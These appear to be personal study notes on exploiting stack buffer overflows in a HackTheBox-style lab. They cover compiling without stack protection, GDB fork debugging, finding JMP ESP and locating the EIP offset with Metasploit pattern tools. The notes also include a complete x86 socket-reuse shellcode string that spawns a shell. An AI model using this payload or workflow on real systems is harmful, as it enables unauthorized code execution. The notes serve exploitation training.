## Goals
* To exploit BO
* Good ref (Linux): https://reboare.github.io/htb/htb-jail.html

## What to look for
* Source code with array[xx]

## To compile without stack protection
* gcc -o jail jail.c -m32 -z execstack
* service jail stop
* cp jail /usr/local/bin/jail
* service jail start

## To debug for Linux executable
In Kali, to use the below mode in GDB to make the process debug the forked process (optionally). "jail" is the executable to run.
* `apt-get install gdb`
* **NEED TO USE gcc -ggdb to compile!!!!**
* https://web.eecs.umich.edu/~sugih/pointers/summary.html
* `gdb jail`
* `list 1`
* `info inferiors`
* `(gdb) set follow-fork-mode child`
* `(gdb) set detach-on-fork off`
* `break 22`
* `run &`
* `continue &`
* `i i`
* `i r`

To find JMP ESP: 
* **`find /b <from addr>, <to addr>, 0xff, 0xe4`**

## Socket reuse (Optional)
In case the firewall blocks outgoing connection
* https://d3fa1t.ninja/2017/09/17/linux-x86-one-way-shellcode-socket-reuse/
* `payload="\x31\xc0\x50\x50\x89\xe7\x6a\x10\x54\x57\x50\x89\xe1\x6a\x07\x5b\xff\x01\x6a\x66\x58\xcd\x80\x85\xc0\x75\xf5\x68\xc0\xa8\xff\x6e\x80\x74\x24\x02\xff\x58\x39\x47\x04\x75\xe5\x31\xc0\x5b\x6a\x03\x59\x49\xb0\x3f\xcd\x80\x85\xc0\x75\xf7\x90\x90\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\x99\xb0\x0b\xcd\x80"`

## Exploit payload framework
To write payload program fast and return shell to the same socket.
* https://github.com/lethanhtung01011980/pwntools

## Pattern
* `/usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l 50`
* EIP Address is at 0x62413961 `/usr/share/metasploit-framework/tools/exploit/pattern_offset.rb -l 50 -q 0x62413961`
